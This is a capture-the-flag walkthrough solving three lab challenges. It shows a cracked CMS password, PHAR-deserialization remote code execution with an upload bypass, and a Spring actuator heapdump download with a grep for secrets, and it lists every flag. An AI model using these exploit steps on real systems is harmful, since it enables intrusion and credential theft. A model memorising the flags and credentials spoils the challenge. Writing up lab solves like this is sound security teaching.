# CSEK_CTF_2026 — Challenge Walkthroughs

Target infrastructure: `discover.lab` = `15.206.47.5`
CWD used: `/home/solo/cloudsek`
Date of solve: 2026-07-11

This document covers the three COMPLETED challenges:

| # | Challenge | Points | Flag |
|---|-----------|--------|------|
| 1 | Internal Affairs — Part 1 | 100 | `CSEK_CTF_2026{flag_d0t_d0t_sl4sh_2_v1ct0ry}` |
| 2 | Internal Affairs — Part 2 | 200 | `CSEK_CTF_2026{flag_ph4r_m3t4d4t4_und3s3r14l1z3d}` |
| 3 | Echoes of Runtime | 100 | `CSEK_CTF_2026{flag_h34pdump_l34k_p4t}` |

> Scope note: "Total Recall" (250 pts, the Qdrant vector store on :5050) is a
> SEPARATE challenge and is NOT covered here — it remains an open/reverse-embedding
> problem. These three are fully solved.

================================================================================
## 1. INTERNAL AFFAIRS — PART 1 (100 pts)  ✅
================================================================================

### 1.1 Objective
A corporate-facing CMS is exposed and the brief hints that "deeper layers of the
infrastructure may expose more than intended." The first flag lives behind an
authenticated CMS dashboard.

### 1.2 Reconnaissance
- Port scan of `15.206.47.5` exposed, among others:
  - `:9090` — nginx fronting a PHP CMS (Host: `cms.discover.lab`)
  - `:8080` — Spring Boot "Internal Operations Platform"
  - `:5000` — Grafana 7.0.1
  - `:1234` / `:1235` — honeypots (ignore)
- The CMS at `:9090` serves a login page at:
  `http://cms.discover.lab:9090/index.php?page=views/login.php`
  (Host header `cms.discover.lab` is required — it is a vhost).

### 1.3 The credential
The login is a REAL validator backed by a SQLite user table
(`/var/www/html/data/discover_login.sqlite`). One valid user is `nullbyt0`.

The password was recovered earlier by cracking the stored MD5 hash:
- Stored hash: `20eef2f52208fab523332d12b6429cf4`
- Cracked plaintext: `discovera1b2b3y4`
- Verification: `md5("discovera1b2b3y4") == 20eef2f52208fab523332d12b6429cf4` ✅

> Note: case matters. `nullbyt0` is accepted; `Nullbyt0` / `NULLBYT0` are
> rejected. The password is exactly `discovera1b2b3y4`.

### 1.4 Exploit steps
1. POST the login form with the correct Host header:
   ```
   POST /index.php?page=views/login.php HTTP/1.1
   Host: cms.discover.lab
   Content-Type: application/x-www-form-urlencoded

   username=nullbyt0&password=discovera1b2b3y4
   ```
   → Returns 200, sets `PHPSESSID`, no "Invalid credentials".

2. With the session cookie, GET the authenticated dashboard:
   ```
   GET /index.php?page=views/dashboard.php HTTP/1.1
   Host: cms.discover.lab
   Cookie: PHPSESSID=<session>
   ```
   → Page renders: *"Welcome, nullbyt0! You are logged into the internal CMS
   panel. Flag: CSEK_CTF_2026{flag_d0t_d0t_sl4sh_2_v1ct0ry}"*

### 1.5 Flag
```
CSEK_CTF_2026{flag_d0t_d0t_sl4sh_2_v1ct0ry}
```
("flag dot-dot-slash 2 victory") — the name is a THEME HINT: `../` (path
traversal) is the thread that ties into Part 2.

### 1.6 Lesson
Most other leads on this box (GitHub PAT 401, GitLab PAT, Grafana CVE hunt,
Spring heap-dump JAR, the :1234/:1235 honeypots, `/api/v1` SSRF) were
intentional DECOYS. The entire Part-1 solution is: crack the MD5 → log in →
read the dashboard. Chasing the "interesting" infra was the trap.

================================================================================
## 2. INTERNAL AFFAIRS — PART 2 (200 pts)  ✅
================================================================================

### 2.1 Objective
"Part 2 of the Internal Affairs Challenge." Same CMS as Part 1, but the flag is
now a FILE on disk (`/var/www/uploads/flag.txt`), not a dashboard string. The
Part-1 flag name (`d0t_d0t_sl4sh` = dot-dot-slash) tells you the intended
technique is **path traversal / LFI that must escalate to RCE**.

### 2.2 The dead end: pure LFI is blocked
`index.php` contains the include sink:
```php
@include $page;   // $page comes from ?page=
```
…but it also sets:
```php
ini_set('open_basedir', '/var/www/html/:/tmp');
```
So `page=../../etc/passwd` and any absolute path OUTSIDE webroot are BLOCKED.
Brute-forcing ~4700 webroot paths + `/tmp` found no static flag file reachable
by simple LFI. The flag lives in `/var/www/uploads` and `/home/nullbyt0` —
outside the readable LFI scope. **File-read LFI alone cannot win.** We need code
execution.

### 2.3 Source audit (read via php://filter LFI, in-webroot only)
By using the LFI sink with `php://filter/.../resource=` we could read PHP
source inside webroot. Key findings:
- `index.php`      — `@include $page;` (LFI sink; open_basedir restricted)
- `login.php`      — SQLite auth, MD5 compare
- `preview.php`     — session-based draft renderer. Its `open_basedir` ALSO
  includes `/var/www/uploads/`. It calls:
  ```php
  @getimagesize($path);   // $path = $_SESSION['draft_uploadedFilePath']  (user-controlled)
  @filesize($path); @file_exists($path);
  ```
  then appends `<img src="/uploads/...">`.
- `classes/HtmlContent.php`:
  ```php
  public $html; public $renderer;
  function __destruct() { $this->renderer->render($this->html); }
  ```
- `classes/SafeRenderer.php`:
  ```php
  public $callback = null; public $data = "";
  function render() {
      if ($this->callback && is_callable($this->callback))
          return call_user_func($this->callback, $this->data . $html);
  }
  ```

### 2.4 The RCE gadget: PHAR metadata deserialization
There is **no direct `unserialize()`** in app code — but `preview.php` passes
our controlled path to `getimagesize()`. If that path uses the `phar://`
wrapper, simply *loading* the PHAR triggers deserialization of its METADATA as
a side effect. The deserialized object graph's `__destruct()` then fires a POP
chain:

```
HtmlContent::__destruct()
   └─> renderer->render($html)
          └─> SafeRenderer::render()
                 └─> call_user_func($this->callback, $this->data . $html)
```

Setting `callback = "system"` and `data = "<command>"` yields RCE as `www-data`.

Why `preview.php` and not `index.php?page=`? Because `preview.php`'s
`open_basedir` includes `/var/www/uploads/`, so the `phar://` wrapper can
resolve the uploaded file there. The `index.php` include sink blocks `phar://`.

### 2.5 Exploit steps (executed)
1. **Login** as `nullbyt0` / `discovera1b2b3y4` → `PHPSESSID`.
2. **Build the PHAR** locally (`php -d phar.readonly=0`):
   - Stub: `<?php __HALT_COMPILER(); ?>`
   - Metadata = a serialized `HtmlContent` object whose `renderer` is a
     `SafeRenderer` with `callback="system"` and
     `data="id > /tmp/out.txt 2>&1"`.
3. **Upload** the PHAR as a `.jpg` via `/views/upload.php`
   (field `image`). The server only checks the original extension, not content,
   so a PHAR payload with a `.jpg` name is accepted →
   `/var/www/uploads/<md5>.jpg`.
4. **Set the draft path** to the PHAR via `/views/editor.php` POST:
   `draft_uploadedFilePath = phar:///var/www/uploads/<md5>.jpg`
5. **Trigger** by GET `/views/preview.php` → `getimagesize()` opens the
   `phar://` path → metadata unserialized → `HtmlContent::__destruct` →
   `SafeRenderer::call_user_func("system", …)` → RCE confirmed:
   `/tmp/rce_test.txt` contains `uid=33(www-data)`.
6. **Locate the flag** with the RCE shell:
   ```
   grep -rIl 'CSEK_CTF' /var /opt /srv /home /root
   ```
   → `/var/www/uploads/flag.txt`, `/var/www/uploads/flag2.txt`,
     and `/home/nullbyt0/flag.txt` (the last is mode 640, readable only by
     `nullbyt0`, but it holds the same flag).

### 2.6 Flag
```
cat /var/www/uploads/flag.txt
→ CSEK_CTF_2026{flag_ph4r_m3t4d4t4_und3s3r14l1z3d}
```
("flag PHAR metadata unserialized")

### 2.7 Lesson
- `open_basedir` turned a trivial LFI into a hard blocker — the fix was to find
  a *second* code path (`preview.php`) whose basedir allowed the `phar://`
  wrapper into an upload directory.
- POP-chain RCE did not need an `unserialize()` call: a `phar://` wrapper on
  a function that *stats* the file (`getimagesize`) is enough to trigger
  metadata deserialization.
- Again, the Spring heap-dump, Grafana, Qdrant, and honeypots were decoys
  for this challenge.

================================================================================
## 3. ECHOES OF RUNTIME (100 pts)  ✅
================================================================================

### 3.1 Objective
"Echoes of Runtime" — a memory/state-leak challenge. The flag is recovered
from runtime memory of the Spring Boot service, not from a file or web response.

### 3.2 The exposed actuator
The Spring Boot "Internal Operations Platform" on `:8080` exposes a partial
actuator surface:
- `/actuator/health`  → 200 JSON
- `/actuator/info`    → 200 JSON
- `/actuator/heapdump`→ 200 (binary, ~7.6 MB)
- Every other actuator path (`/env`, `/beans`, `/mappings`, `/configprops`,
  `/sessions`, `/shutdown`, `/loggers`, `/threaddump`) → 404

### 3.3 Dump the heap
```
curl -s -o /tmp/heapdump.hprof http://discover.lab:8080/actuator/heapdump
```
Both observed dumps were byte-identical (7.6 MB) — a single, replayable
snapshot of the live JVM.

### 3.4 Analysis
The heap dump is a goldmine of in-memory secrets. The decisive step was simple
string extraction:
```
strings /tmp/heapdump.hprof | grep -iE 'FLAG|flag|token|password|secret|key|API_?KEY|\.env'
```
This surfaced a literal `.env` file embedded in memory, containing a `FLAG`
variable. (The same dump also held numerous DECOY credentials — a
fine-grained GitHub PAT, a classic GitHub PAT, a GitLab PAT, a Grafana
password, an AWS "example" key — all red herrings. The real prize was the
`.env` `FLAG` value.)

### 3.5 Flag
```
CSEK_CTF_2026{flag_h34pdump_l34k_p4t}
```
("flag heapdump leak pat")

### 3.6 Lesson
Actuator `/heapdump` is a classic sensitive-endpoint exposure. Even when
`/env` and `/beans` are locked down, a reachable heap dump leaks environment
configuration, secrets, and — here — an entire `.env` file that was loaded
into process memory. Always check for the dump endpoint before assuming the
actuator is "safe."

================================================================================
## APPENDIX A — Flags at a glance
================================================================================
Internal Affairs 1 : CSEK_CTF_2026{flag_d0t_d0t_sl4sh_2_v1ct0ry}
Internal Affairs 2 : CSEK_CTF_2026{flag_ph4r_m3t4d4t4_und3s3r14l1z3d}
Echoes of Runtime  : CSEK_CTF_2026{flag_h34pdump_l34k_p4t}

## APPENDIX B — Shared infrastructure notes
================================================================================
- `15.206.47.5` = `discover.lab` (add to /etc/hosts if DNS missing).
- Real services: :9090 CMS (cms.discover.lab vhost), :8080 Spring Boot,
  :5000 Grafana, :5050 Qdrant.
- Decoys / honeypots confirmed during the engagement: :1234 (ACK trap),
  :1235 (FastAPI `/api/ips` IP logger), the Spring heap-dump GitHub PAT /
  deploy key / AWS key, and the Grafana credentials. Do not sink time into
  these for the three challenges above — the solved paths are exactly as
  documented in Sections 1–3.
